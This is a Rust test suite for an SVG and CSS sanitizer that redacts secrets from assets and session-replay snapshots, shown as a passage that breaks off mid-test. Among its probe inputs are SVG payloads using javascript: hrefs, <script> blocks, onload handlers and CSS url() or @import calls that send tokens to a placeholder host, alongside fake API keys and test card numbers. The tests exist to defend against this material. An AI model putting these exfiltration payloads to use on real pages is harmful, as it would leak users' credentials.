use super::*;
use base64::Engine;
use base64::engine::general_purpose::STANDARD;

const X: &str = r##"xmlns="http://www.w3.org/2000/svg""##;
const SK: &str = "sk_live_51HxyzABCDEF0123456789abcd";

fn sanitize(svg: &str) -> Option<String> {
    Redactor::new().sanitize_svg(svg)
}

/// Every case is dropped, or kept with none of its secrets.
fn safe(name: &str, svg: &str, secrets: &[&str]) {
    if let Some(out) = sanitize(svg) {
        for secret in secrets {
            assert!(!out.contains(secret), "{name}: {secret} survived\n{out}");
        }
    }
}

#[test]
fn the_round_three_probes_are_dropped_or_kept_safe() {
    let cases: [(&str, String, &[&str]); 17] = [
        (
            "cdata-style",
            format!(
                "<svg {X}><style><![CDATA[.a{{fill:url(https://x.test/p.png?token=SECRETTOK9)}}]]></style></svg>"
            ),
            &["SECRETTOK9"],
        ),
        (
            "cdata-text",
            format!("<svg {X}><text><![CDATA[key {SK} api_key=SECRETKEY8]]></text></svg>"),
            &["sk_live_51", "SECRETKEY8"],
        ),
        (
            "hash-attr",
            format!("<svg {X}><g aria-label=\"#order {SK} api_key=SECRETKEY7\"><title>t</title></g></svg>"),
            &["sk_live_51", "SECRETKEY7"],
        ),
        (
            "geometry-text",
            format!(
                "<svg {X}><rect width=\"{SK}\" x=\"api_key=SECRETKEY6\" height=\"4111 1111 1111 1111\"/></svg>"
            ),
            &["sk_live_51", "SECRETKEY6", "4111 1111 1111 1111"],
        ),
        (
            "animate-values",
            format!(
                "<svg {X}><image><animate attributeName=\"href\" values=\"https://x.test/a.png?token=SECRETTOK5\"/></image></svg>"
            ),
            &["SECRETTOK5"],
        ),
        (
            "ns-geometry",
            format!("<svg {X}><g foo:d=\"api_key=SECRETKEY4\"/></svg>"),
            &["SECRETKEY4"],
        ),
        (
            "data-key",
            format!(
                "<svg {X}><g data-api-key=\"Zq8LmN3pQr7Tx2Vw\" data-token=\"opaqueTokenValue123\" data-password=\"hunter2hunter2\"/></svg>"
            ),
            &["Zq8LmN3pQr7Tx2Vw", "opaqueTokenValue123", "hunter2hunter2"],
        ),
        (
            "amp-query",
            format!(
                "<svg {X}><image href=\"https://x.test/p.png?a=1&amp;token=SECRETTOK3\" width=\"1\" height=\"1\"/></svg>"
            ),
            &["SECRETTOK3"],
        ),
        (
            "fill-url",
            format!(
                "<svg {X}><rect fill=\"url(https://x.test/p.png?token=SECRETTOK2)\" width=\"1\" height=\"1\"/></svg>"
            ),
            &["SECRETTOK2"],
        ),
        (
            "title-desc",
            format!("<svg {X}><title>api_key=SECRETKEY3</title><desc>{SK}</desc></svg>"),
            &["SECRETKEY3", "sk_live_51"],
        ),
        (
            "foreign-object",
            format!(
                "<svg {X}><foreignObject width=\"10\" height=\"10\"><div xmlns=\"http://www.w3.org/1999/xhtml\"><input type=\"password\" value=\"hunter2secret\"/><span>{SK}</span></div></foreignObject></svg>"
            ),
            &["hunter2secret", "sk_live_51"],
        ),
        (
            "pi",
            format!("<?xml-stylesheet href=\"https://x.test/s.css?token=SECRETPI1\"?><svg {X}/>"),
            &["SECRETPI1"],
        ),
        (
            "doctype-entity",
            format!(
                "<!DOCTYPE svg [<!ENTITY s \"{SK} api_key=SECRETENT1\">]><svg {X}><text>&s;</text></svg>"
            ),
            &["sk_live_51", "SECRETENT1"],
        ),
        (
            "gt-in-attr",
            format!("<svg {X}><g aria-label=\"a>b api_key=SECRETGT1 {SK}\"/></svg>"),
            &["SECRETGT1", "sk_live_51"],
        ),
        (
            "entity-text",
            format!(
                "<svg {X}><text>sk&#95;live&#95;51HxyzABCDEF0123456789abcd api&#95;key=SECRETENT2</text></svg>"
            ),
            &["SECRETENT2", "51HxyzABCDEF"],
        ),
        (
            "style-in-svg",
            format!("<svg {X}><style>.a{{fill:url(https://x.test/p.png?token=SECRETCSS1)}}</style></svg>"),
            &["SECRETCSS1"],
        ),
        (
            "comment-gt",
            format!("<svg {X}><!-- a>b api_key=SECRETCOM1 --></svg>"),
            &["SECRETCOM1"],
        ),
    ];
    for (name, svg, secrets) in &cases {
        safe(name, svg, secrets);
    }
}

#[test]
fn the_round_four_probes_are_dropped_or_kept_safe() {
    let nested = STANDARD.encode(format!("<svg {X}><text>{SK} api_key=SECRETNEST1</text></svg>"));
    let cases: Vec<(&str, String, Vec<&str>)> = vec![
        (
            "p1-decode-cjk-text",
            format!("<svg {X}><text>R&D研究開発の</text></svg>"),
            vec![],
        ),
        (
            "p1-decode-cjk-attr",
            format!("<svg {X}><g aria-label=\"&日本語のテキスト\"/></svg>"),
            vec![],
        ),
        (
            "p2-doctype-charref",
            format!(
                "<!DOCTYPE svg [<!ENTITY s \"sk&#95;live&#95;51HxyzABCDEF0123456789abcd api&#95;key=SECRETENT3\">]><svg {X}><text>&s;</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETENT3"],
        ),
        (
            "p3-doctype-split",
            format!(
                "<!DOCTYPE svg [<!ENTITY a \"sk_live_\"><!ENTITY b \"51HxyzABCDEF0123456789abcd\">]><svg {X}><text>&a;&b;</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p4-cdata-split",
            format!(
                "<svg {X}><text>sk_live_<![CDATA[51HxyzABCDEF0123456789abcd]]> api_key=<![CDATA[SECRETSPLIT1]]></text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETSPLIT1"],
        ),
        (
            "p5-comment-split",
            format!(
                "<svg {X}><text>sk_live_<!-- -->51HxyzABCDEF0123456789abcd api_key=<!---->SECRETSPLIT2</text></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd", "SECRETSPLIT2"],
        ),
        (
            "p6-pi-split",
            format!("<svg {X}><text>api_key=<?x?>SECRETSPLIT3</text></svg>"),
            vec!["SECRETSPLIT3"],
        ),
        (
            "p8-fragment-keyname",
            format!(
                "<svg {X}><g data-api-key=\"#Zq8LmN3pQr7Tx2Vw\" data-token=\"#opaqueTokenValue123\" password=\"#hunter2hunter2\" data-secret=\"#s3cr3tValue99\"/></svg>"
            ),
            vec![
                "Zq8LmN3pQr7Tx2Vw",
                "opaqueTokenValue123",
                "hunter2hunter2",
                "s3cr3tValue99",
            ],
        ),
        (
            "p9-nested-b64",
            format!(
                "<svg {X}><image href=\"data:image/svg+xml;base64,{nested}\" width=\"9\" height=\"9\"/></svg>"
            ),
            vec![nested.as_str()],
        ),
        (
            "p9-nested-pct",
            format!(
                "<svg {X}><image href=\"data:image/svg+xml,%3Csvg%3E%3Ctext%3Eapi_key%3DSECRETNEST2%20{SK}%3C%2Ftext%3E%3C%2Fsvg%3E\"/></svg>"
            ),
            vec!["SECRETNEST2", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p9-nested-css",
            format!("<svg {X}><rect style=\"fill:url(data:image/svg+xml;base64,{nested})\"/></svg>"),
            vec![nested.as_str()],
        ),
        (
            "p9-data-text",
            format!("<svg {X}><image href=\"data:text/plain,api_key=SECRETDT1 {SK}\"/></svg>"),
            vec!["SECRETDT1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p10-js-href",
            format!(
                "<svg {X}><a href=\"javascript:fetch('https://x.test/?token=SECRETJS1')\"><text>t</text></a></svg>"
            ),
            vec!["SECRETJS1"],
        ),
        (
            "p11-import",
            format!("<svg {X}><style>@import url(\"https://x.test/s.css?token=SECRETIMP1\");</style></svg>"),
            vec!["SECRETIMP1"],
        ),
        (
            "p13-script",
            format!("<svg {X}><script>fetch(\"https://x.test/?token=SECRETSCR1\")</script></svg>"),
            vec!["SECRETSCR1", "<script"],
        ),
        (
            "p14-set-animate",
            format!(
                "<svg {X}><image><set attributeName=\"href\" to=\"https://x.test/a.png?token=SECRETSET1\"/></image></svg>"
            ),
            vec!["SECRETSET1"],
        ),
        (
            "p15-luhn-x",
            format!(
                "<svg {X}><rect x=\"4111111111111111\" y=\"5555555555554444\" width=\"1\" height=\"1\"/></svg>"
            ),
            vec!["4111111111111111", "5555555555554444"],
        ),
        (
            "p15-luhn-multi",
            format!(
                "<svg {X} viewBox=\"4111 1111 1111 1111\"><polyline points=\"4111 1111 1111 1111\"/><path d=\"M4111111111111111 0\" stroke-dasharray=\"4111111111111111\"/></svg>"
            ),
            vec!["4111111111111111"],
        ),
        (
            "p16-tag-junk",
            format!("<svg {X}><g a=\"1\" {SK} api_key=SECRETJUNK1 b=\"2\"/></svg>"),
            vec!["SECRETJUNK1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-close-junk",
            format!("<svg {X}><g></g api_key=SECRETJUNK2></svg>"),
            vec!["SECRETJUNK2"],
        ),
        (
            "p16-elem-name",
            format!("<svg {X}><{SK}/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-attr-name",
            format!("<svg {X}><g {SK}=\"1\"/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p16-unquoted",
            format!("<svg {X}><g aria-label=api_key=SECRETUNQ1 /></svg>"),
            vec!["SECRETUNQ1"],
        ),
        (
            "p17-decl-junk",
            format!("<?xml version=\"1.0\" api_key=\"SECRETDECL1\" {SK}?><svg {X}/>"),
            vec!["SECRETDECL1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p18-unterminated-cdata",
            format!("<svg {X}><text><![CDATA[{SK} api_key=SECRETUC1</text></svg>"),
            vec!["SECRETUC1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p19-comment-dashes",
            format!("<svg {X}><!-- a -- > api_key=SECRETCOM2 --><!-- b --->api_key=SECRETCOM3</svg>"),
            vec!["SECRETCOM2", "SECRETCOM3"],
        ),
        (
            "p20-nested-cdata",
            format!(
                "<svg {X}><text><![CDATA[a<![CDATA[api_key=SECRETNC1]]>tail api_key=SECRETNC2]]></text></svg>"
            ),
            vec!["SECRETNC1", "SECRETNC2"],
        ),
        (
            "p21-attr-case",
            format!("<svg {X}><image HREF=\"https://x.test/p.png?token=SECRETCASE1\"/></svg>"),
            vec!["SECRETCASE1"],
        ),
        (
            "p22-dup-attr",
            format!("<svg {X}><image href=\"#a\" href=\"https://x.test/p.png?token=SECRETDUP1\"/></svg>"),
            vec!["SECRETDUP1"],
        ),
        (
            "p24-tspan-split",
            format!("<svg {X}><text>sk_live_<tspan>51HxyzABCDEF0123456789abcd</tspan></text></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p25-fragment-secret",
            format!("<svg {X}><use href=\"##{SK}\"/><g id=\"{SK}\"/></svg>"),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p26-zero-pad-charref",
            format!(
                "<svg {X}><g aria-label=\"sk&#000000095;live&#000000095;51HxyzABCDEF0123456789abcd\"/></svg>"
            ),
            vec!["51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p30-css-escape",
            format!("<svg {X}><rect fill=\"\\75 rl(https://x.test/p.png?token=SECRETESC1)\"/></svg>"),
            vec!["SECRETESC1"],
        ),
        (
            "p31-email",
            format!("<svg {X}><text>jane.doe@example.com</text></svg>"),
            // Text in a <text> is now kept as the text pass leaves it, as the
            // page's own text is (below).
            vec![],
        ),
        (
            "p32-onload",
            format!(
                "<svg {X} onload=\"fetch('https://x.test/?token=SECRETON1')\"><g onclick=\"k='{SK}'\"/></svg>"
            ),
            vec!["SECRETON1", "51HxyzABCDEF0123456789abcd"],
        ),
        (
            "p33-xmlns-uri",
            format!("<svg {X} xmlns:a=\"https://x.test/ns?token=SECRETNS1\"/>"),
            vec!["SECRETNS1"],
        ),
    ];
    for (name, svg, secrets) in &cases {
        safe(name, svg, secrets);
    }
    // Everything else there is more than a drawing: dropped, not kept safe.
    // Plain text in a <text> is now kept, read by the text pass.
    let kept = ["p5-comment-split", "p24-tspan-split", "p31-email"];
    for (name, svg, _) in &cases {
        if !kept.contains(name) {
            assert_eq!(sanitize(svg), None, "{name} should be dropped");
        }
    }
    let email = "jane.doe@example.com";
    assert_eq!(
        sanitize(&format!("<svg {X}><text>{email}</text></svg>")),
        Some(format!(
            "<svg {X}><text>{}</text></svg>",
            Redactor::new().redact_text(email)
        ))
    );
}

#[test]
fn common_icon_sets_come_through() {
    let identical = [
        // Material Symbols.
        r##"<svg xmlns="http://www.w3.org/2000/svg" height="24px" viewBox="0 -960 960 960" width="24px" fill="#e8eaed"><path d="M480-480q-66 0-113-47t-47-113q0-66 47-113t113-47q66 0 113 47t47 113q0 66-47 113t-113 47ZM160-160v-112q0-34 17.5-62.5T224-378q62-31 126-46.5T480-440q66 0 130 15.5T736-378q29 15 46.5 43.5T800-272v112H160Z"/></svg>"##,
        // Material Icons (older).
        r##"<svg xmlns="http://www.w3.org/2000/svg" height="24" viewBox="0 0 24 24" width="24"><path d="M0 0h24v24H0z" fill="none"/><path d="M19 6.41L17.59 5 12 10.59 6.41 5 5 6.41 10.59 12 5 17.59 6.41 19 12 13.41 17.59 19 19 17.59 13.41 12z"/></svg>"##,
        // Lucide / Feather.
        r##"<svg xmlns="http://www.w3.org/2000/svg" width="24" height="24" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="lucide lucide-x"><path d="M18 6 6 18"/><path d="m6 6 12 12"/></svg>"##,
        // Bootstrap Icons.
        r##"<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" fill="currentColor" class="bi bi-check-circle" viewBox="0 0 16 16"><path d="M8 15A7 7 0 1 1 8 1a7 7 0 0 1 0 14m0 1A8 8 0 1 0 8 0a8 8 0 0 0 0 16"/><path d="m10.97 4.97-.02.022-3.473 4.425-2.093-2.094a.75.75 0 0 0-1.06 1.06L6.97 11.03a.75.75 0 0 0 1.079-.02l3.992-4.99a.75.75 0 0 0-1.071-1.05"/></svg>"##,
        // Shapes, gradients, clip paths and references.
        r##"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24"><defs><linearGradient id="g-1" x1="0" y1="0" x2="1" y2="1" gradientTransform="rotate(45 0.5 0.5)"><stop offset="0" stop-color="#4285F4"/><stop offset="1" stop-color="rgb(52, 168, 83)" stop-opacity=".5"/></linearGradient><clipPath id="c"><rect width="24" height="24" rx="4"/></clipPath><symbol id="dot" viewBox="0 0 2 2"><circle cx="1" cy="1" r="1"/></symbol></defs><g clip-path="url(#c)" style="fill: url(#g-1); stroke-width: 1.5"><ellipse cx="12" cy="12" rx="10" ry="6"/><polygon points="0,0 4,0 2,3"/><use xlink:href="#dot" x="2" y="2"/></g></svg>"##,
    ];
    for svg in identical {
        assert_eq!(sanitize(svg).as_deref(), Some(svg));
    }
    // Font Awesome's licence comment, and Heroicons' data-slot, are left out.
    let fa = r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512"><!--! Font Awesome Free 6.5.1 by @fontawesome - https://fontawesome.com License - https://fontawesome.com/license/free Copyright 2023 Fonticons, Inc. --><path d="M256 512A256 256 0 1 0 256 0a256 256 0 1 0 0 512z"/></svg>"##;
    assert_eq!(
        sanitize(fa).as_deref(),
        Some(
            r##"<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 512 512"><path d="M256 512A256 256 0 1 0 256 0a256 256 0 1 0 0 512z"/></svg>"##
        )
    );
    let hero = r##"<svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" aria-hidden="true" data-slot="icon">
  <path stroke-linecap="round" stroke-linejoin="round" d="M6 18 18 6M6 6l12 12"/>
</svg>"##;
    assert_eq!(
        sanitize(hero).as_deref(),
        Some(
            r##"<svg xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24" stroke-width="1.5" stroke="currentColor" aria-hidden="true">
  <path stroke-linecap="round" stroke-linejoin="round" d="M6 18 18 6M6 6l12 12"/>
</svg>"##
        )
    );
    // The XML declaration is written out as the canonical one; single quotes become double.
    assert_eq!(
        sanitize("<?xml version='1.0'\n encoding='utf-8' standalone='no'?>\n<svg xmlns='http://www.w3.org/2000/svg'/>").as_deref(),
        Some(r##"<?xml version="1.0" encoding="UTF-8"?><svg xmlns="http://www.w3.org/2000/svg"/>"##)
    );
}

#[test]
fn an_image_is_kept_only_as_a_fragment_or_a_binary_data_image() {
    let png =
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGNgYGD4DwABBAEAwS2OUAAAAABJRU5ErkJggg==";
    let kept =
        format!("<svg {X}><image href=\"data:image/png;base64,{png}\" width=\"1\" height=\"1\"/></svg>");
    assert_eq!(sanitize(&kept).as_deref(), Some(kept.as_str()));
    for href in [
        format!("data:image/jpeg;base64,{png}"),
        "data:image/png;base64,PGh0bWw+".to_string(),
        "https://x.test/a.png".to_string(),
        "a.png".to_string(),
    ] {
        assert_eq!(
            sanitize(&format!("<svg {X}><image href=\"{href}\"/></svg>")),
            None,
            "{href}"
        );
    }
}

#[test]
fn unterminated_constructs_are_dropped_in_linear_time() {
    let n = 200_000;
    let x = format!("<svg {X}>");
    for unit in [
        "<!-- a>",
        "<![CDATA[a>",
        "<?a>",
        "<!DOCTYPE [>",
        "<a \"b>",
        "<g a=\"",
        "&",
    ] {
        let svg = format!("{x}{}</svg>", unit.repeat(n / unit.len()));
        let started = std::time::Instant::now();
        assert_eq!(sanitize(&svg), None, "{unit}");
        assert!(
            started.elapsed() < std::time::Duration::from_secs(5),
            "{unit}: {:?}",
            started.elapsed()
        );
    }
    let paths = format!(
        "{x}{}</svg>",
        "<path d=\"M12 2l3 7h7l-5.5 4.5 2 7.5z\" fill=\"#F2C14E\"/>".repeat(n / 48)
    );
    let started = std::time::Instant::now();
    assert!(sanitize(&paths).is_some());
    assert!(
        started.elapsed() < std::time::Duration::from_secs(5),
        "{:?}",
        started.elapsed()
    );
}

#[test]
fn many_attributes_are_read_in_linear_time() {
    // A megabyte of distinct data-* attributes, then of plain attributes.
    let many = |prefix: &str| {
        let attributes: String = (0..1_000_000 / 16)
            .map(|i| format!(" {prefix}{i}=\"1\""))
            .collect();
        format!("<svg {X}><g{attributes}/></svg>")
    };
    for svg in [many("data-a"), many("x")] {
        let started = std::time::Instant::now();
        assert_eq!(sanitize(&svg), None);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(2),
            "{:?}",
            started.elapsed()
        );
    }
    // Up to 64 on a tag is fine.
    let attributes: String = (0..60).map(|i| format!(" data-a{i}=\"1\"")).collect();
    assert!(sanitize(&format!("<svg {X}><g{attributes}/></svg>")).is_some());
}

#[test]
fn titles_and_descriptions_are_left_out_with_their_text() {
    let svg = format!(
        "<svg {X}><title id=\"t\">api_key=SECRETTITLE1 <b>x</b></title><desc/><path d=\"M0 0h1\"/><desc>card 4111 1111 1111 1111</desc></svg>"
    );
    assert_eq!(
        sanitize(&svg).as_deref(),
        Some(format!("<svg {X}><path d=\"M0 0h1\"/></svg>").as_str())
    );
    // One that never ends drops the asset.
    assert_eq!(sanitize(&format!("<svg {X}><title>x</svg>")), None);
}

#[test]
fn a_dropped_asset_counts_no_redaction() {
    let mut r = Redactor::new();
    assert_eq!(r.sanitize_svg(&format!("<svg {X}><g id=\"{SK}\"/></svg>")), None);
    assert_eq!(r.count(), 0);
}

/// The masks in `text`.
fn masks(text: &str) -> usize {
    text.matches(crate::redact::MASK).count()
}

#[test]
fn text_is_kept_and_read_whole_by_the_text_pass() {
    // Plain text, with its attributes, comes through as it was.
    let plain = format!(
        "<svg {X} viewBox=\"0 0 100 20\"><text x=\"1 2 3\" y=\"14\" dx=\"1\" font-family=\"'Open Sans', Arial, sans-serif\" font-size=\"12px\" font-weight=\"bold\" text-anchor=\"middle\" style=\"font-family: Arial; letter-spacing: normal\">Total &amp; tax: 42 <tspan fill=\"#c00\">EUR</tspan></text></svg>"
    );
    assert_eq!(sanitize(&plain).as_deref(), Some(plain.as_str()));
    // A secret is masked, one token split across pieces too.
    let cases = [
        format!("<svg {X}><text>key {SK} api_key=SECRETKEY9</text></svg>"),
        format!("<svg {X}><text>sk_live_<tspan>51HxyzABCDEF0123456789abcd</tspan></text></svg>"),
        format!(
            "<svg {X}><text>sk_live_<!-- -->51HxyzABCDEF0123456789abcd api_key=<!---->SECRETSPLIT2</text></svg>"
        ),
        format!(
            "<svg {X}><text><tspan>sk_live_51Hxyz</tspan><tspan>ABCDEF0123456789abcd</tspan></text></svg>"
        ),
    ];
    for svg in &cases {
        let mut r = Redactor::new();
        let out = r.sanitize_svg(svg).unwrap_or_else(|| panic!("kept: {svg}"));
        for secret in [
            "51HxyzABCDEF",
            "ABCDEF0123456789abcd",
            "SECRETKEY9",
            "SECRETSPLIT2",
        ] {
            assert!(!out.contains(secret), "{secret} survived\n{out}");
        }
        assert!(masks(&out) >= 1 && r.count() >= 1, "{out}");
    }
    // What is not plain text or a <tspan> in it still drops the asset.
    for svg in [
        format!("<svg {X}><text><![CDATA[{SK}]]></text></svg>"),
        format!("<svg {X}><text>sk&#95;live</text></svg>"),
        format!("<svg {X}><text>a<?x?>b</text></svg>"),
        format!("<svg {X}><text>a<rect width=\"1\"/></text></svg>"),
        format!("<svg {X}><text>a<text>b</text></text></svg>"),
        format!("<svg {X}><tspan>a</tspan></svg>"),
        format!("<svg {X}><g>a</g></svg>"),
        format!("<svg {X}><text>a</svg>"),
        format!("<svg {X}><text font-family=\"url(https://x.test/?token=SECRETFF1)\">a</text></svg>"),
        format!("<svg {X}><text font-family=\"{SK}\">a</text></svg>"),
    ] {
        let mut r = Redactor::new();
        assert_eq!(r.sanitize_svg(&svg), None, "{svg}");
        assert_eq!(r.count(), 0, "{svg}");
    }
}

#[test]
fn text_counts_before_and_after() {
    // Before, an SVG with any <text> was dropped: none of these was shown.
    // Now each is shown with its secrets masked.
    let inputs = [
        format!("<svg {X}><text>Plan: Pro</text></svg>"),
        format!("<svg {X}><text>key {SK}</text></svg>"),
        format!("<svg {X}><text>sk_live_<tspan>51HxyzABCDEF0123456789abcd</tspan></text></svg>"),
        format!("<svg {X}><text>card 4111 1111 1111 1111</text></svg>"),
    ];
    let mut kept = 0;
    let mut masked = 0;
    for svg in &inputs {
        if let Some(out) = sanitize(svg) {
            kept += 1;
            masked += masks(&out);
        }
    }
    eprintln!("svg text: {kept} of {} kept, {masked} masks", inputs.len());
    assert_eq!((kept, masked), (4, 3));
}

mod page {
    use super::super::super::ReplayPage;
    use super::*;
    use serde_json::{Value, json};

    fn snapshot(body: Vec<Value>) -> Value {
        json!({"type": 2, "timestamp": 1000, "data": {"node": {"type": 0, "id": 1, "childNodes": [
            {"type": 2, "tagName": "html", "attributes": {}, "id": 3, "childNodes": [
                {"type": 2, "tagName": "body", "attributes": {}, "id": 4, "childNodes": body}
            ]}
        ]}, "initialOffset": {"top": 0, "left": 0}}})
    }

    fn svg(id: u64, tag: &str, attributes: Value, children: Vec<Value>) -> Value {
        json!({"type": 2, "tagName": tag, "attributes": attributes, "childNodes": children, "id": id, "isSVG": true})
    }

    fn text(id: u64, content: &str) -> Value {
        json!({"type": 3, "textContent": content, "id": id})
    }

    fn cdata(id: u64) -> Value {
        json!({"type": 4, "textContent": "", "id": id})
    }

    fn redacted(r: &mut Redactor, body: Vec<Value>) -> String {
        let mut page = ReplayPage::new();
        r.redact_replay_event(&mut page, snapshot(body))
            .expect("kept")
            .to_string()
    }

    #[test]
    fn a_token_split_by_cdata_in_an_svg_text_is_masked() {
        let split = ["sk_live_51Hxyz", "ABCDEF0123456789abcd"];
        for piece in split {
            assert_eq!(Redactor::new().redact_text(piece), piece);
        }
        let mut r = Redactor::new();
        let out = redacted(
            &mut r,
            vec![svg(
                10,
                "svg",
                json!({}),
                vec![svg(
                    11,
                    "text",
                    json!({"x": "0"}),
                    vec![text(12, split[0]), cdata(13), text(14, split[1])],
                )],
            )],
        );
        assert!(!out.contains(split[1]) && !out.contains("51Hxyz"), "{out}");
        assert_eq!(masks(&out), 1, "{out}");
        assert_eq!(r.count(), 1);
        // Text split by CDATA that is no token stays as it was.
        let mut r = Redactor::new();
        let out = redacted(
            &mut r,
            vec![svg(
                10,
                "text",
                json!({}),
                vec![text(12, "Plan "), cdata(13), text(14, "Pro")],
            )],
        );
        assert!(out.contains("\"Plan \"") && out.contains("\"Pro\""), "{out}");
        assert_eq!(r.count(), 0);
    }

    #[test]
    fn path_data_gets_no_token_shapes_but_text_in_a_d_does() {
        let paths = [
            "M480-480q-66 0-113-47t-47-113q0-66 47-113t113-47q66 0 113 47t47 113q0 66-47 113t-113 47ZM160-160v-112q0-34 17.5-62.5T224-378q62-31 126-46.5T480-440q66 0 130 15.5T736-378q29 15 46.5 43.5T800-272v112H160Z",
            "M10.97 4.97a.75.75 0 0 1 1.07 1.05l-3.99 4.99a.75.75 0 0 1-1.08.02L4.324 8.384a.75.75 0 1 1 1.06-1.06l2.094 2.093 3.473-4.425z",
            PATH_SHAPED,
        ];
        let body = |d: &str| {
            vec![svg(
                10,
                "svg",
                json!({}),
                vec![svg(11, "path", json!({"d": d}), vec![])],
            )]
        };
        let mut before = 0;
        for d in paths {
            if Redactor::new().redact_text(d) != d {
                before += 1;
            }
            let mut r = Redactor::new();
            let out = redacted(&mut r, body(d));
            assert!(out.contains(d), "{out}");
            assert_eq!(r.count(), 0, "{d}");
        }
        eprintln!(
            "path data: {before} of {} masked by the text pass, 0 now",
            paths.len()
        );
        assert!(before >= 1);
        // A `d` that is not path data gets the text pass.
        for d in [
            format!("M0 0 {SK}"),
            "M4111111111111111 0".to_string(),
            "api_key=SECRETD1".to_string(),
        ] {
            let mut r = Redactor::new();
            let out = redacted(&mut r, body(&d));
            assert!(!out.contains(&d) && r.count() >= 1, "{out}");
        }
        // A value seen before is masked in path data too.
        let mut r = Redactor::new();
        let seen = "M1047L2093L3311";
        assert_ne!(
            r.redact_text(&format!("password={seen}")),
            format!("password={seen}")
        );
        assert_ne!(r.redact_text(seen), seen, "remembered");
        let out = redacted(&mut r, body(&format!("M0 0 {seen}")));
        assert!(!out.contains(seen), "{out}");
    }

    /// Long path data the text pass took for a token.
    const PATH_SHAPED: &str = "M12 2C6.477 2 2 6.484 2 12.017c0 4.425 2.865 8.18 6.839 9.504.5.092.682-.217.682-.483 0-.237-.008-.868-.013-1.703-2.782.605-3.369-1.343-3.369-1.343-.454-1.158-1.11-1.466-1.11-1.466-.908-.62.069-.608.069-.608 1.003.07 1.531 1.032 1.531 1.032.892 1.53 2.341 1.088 2.91.832.092-.647.35-1.088.636-1.338-2.22-.253-4.555-1.113-4.555-4.951 0-1.093.39-1.988 1.029-2.688-.103-.253-.446-1.272.098-2.65 0 0 .84-.27 2.75 1.026A9.564 9.564 0 0112 6.844c.85.004 1.705.115 2.504.337 1.909-1.296 2.747-1.027 2.747-1.027.546 1.379.202 2.398.1 2.651.64.7 1.028 1.595 1.028 2.688 0 3.848-2.339 4.695-4.566 4.943.359.309.678.92.678 1.855 0 1.338-.012 2.419-.012 2.747 0 .268.18.58.688.482A10.019 10.019 0 0022 12.017C22 6.484 17.522 2 12 2z";

    #[test]
    fn an_escaped_token_in_the_pages_css_is_masked() {
        let token = "sk_live_51HxyzABCDEF0123456789abcd";
        let cases = [
            // A token, its first letter escaped.
            (
                ".a::after{content:\"\\73 k_live_51HxyzABCDEF0123456789abcd\"}",
                token,
            ),
            (
                ".a::after{content:\"\\000073k_live_51HxyzABCDEF0123456789abcd\"}",
                token,
            ),
            (
                ".a::after{content:\"\\s\\k_live_51HxyzABCDEF0123456789abcd\"}",
                token,
            ),
        ];
        let mut before = 0;
        let mut after = 0;
        for (css, _) in cases {
            let mut r = Redactor::new();
            let out = r.redact_css(css);
            assert!(!out.contains("51HxyzABCDEF"), "{out}");
            assert!(out.starts_with(".a::after{content:\""), "{out}");
            after += masks(&out);
            // As it was: the escapes not read.
            let mut r = Redactor::new();
            let read_as_is = r.around_memory(css, |r, text| r.token_shapes_masked(text));
            before += read_as_is.map_or(0, |out| masks(&out));
        }
        // A value seen before, escaped (`\53 ECRET…`).
        let mut r = Redactor::new();
        assert_ne!(r.redact_text("api_key=SECRETVALUE91"), "api_key=SECRETVALUE91");
        let css = ".b::before{content:\"\\53 ECRETVALUE91\"}";
        let out = r.redact_css(css);
        assert!(!out.contains("ECRETVALUE91"), "{out}");
        after += masks(&out);
        eprintln!("escaped css: {before} masks as it was, {after} now");
        assert_eq!((before, after), (0, 4));
        // Escapes that read as nothing more are left as they are.
        let mut r = Redactor::new();
        for css in [
            ".\\31 0{color:red}",
            "a::after{content:\"\\201C\\\"\"}",
            ".a\\:hover{x:y}",
        ] {
            assert_eq!(r.redact_css(css), css);
        }
        assert_eq!(r.count(), 0);
    }

    /// A webhook secret split by a `<tspan>`: neither piece is one alone.
    const WHSEC: [&str; 2] = ["whsec_", "SVGQ9r8GKYqrTwjUPD8ILPZIo2La"];

    fn add(parent: u64, next: Option<u64>, node: Value) -> Value {
        json!({"parentId": parent, "nextId": next, "node": node})
    }

    fn mutation(adds: Vec<Value>) -> Value {
        json!({"type": 3, "timestamp": 2000, "data": {"source": 0, "adds": adds,
            "removes": [], "texts": [], "attributes": []}})
    }

    #[test]
    fn a_token_split_by_a_tspan_in_a_page_svg_text_is_masked() {
        for piece in WHSEC {
            assert_eq!(Redactor::new().redact_text(piece), piece);
        }
        let whole = WHSEC.concat();
        assert_ne!(Redactor::new().redact_text(&whole), whole);
        // In the snapshot, the <tspan> in the middle of the <text>, and in a
        // <textPath> in it.
        for wrap in ["tspan", "textPath"] {
            let mut r = Redactor::new();
            let out = redacted(
                &mut r,
                vec![svg(
                    10,
                    "svg",
                    json!({}),
                    vec![svg(
                        11,
                        "text",
                        json!({}),
                        vec![
                            text(12, WHSEC[0]),
                            svg(13, wrap, json!({}), vec![text(14, WHSEC[1])]),
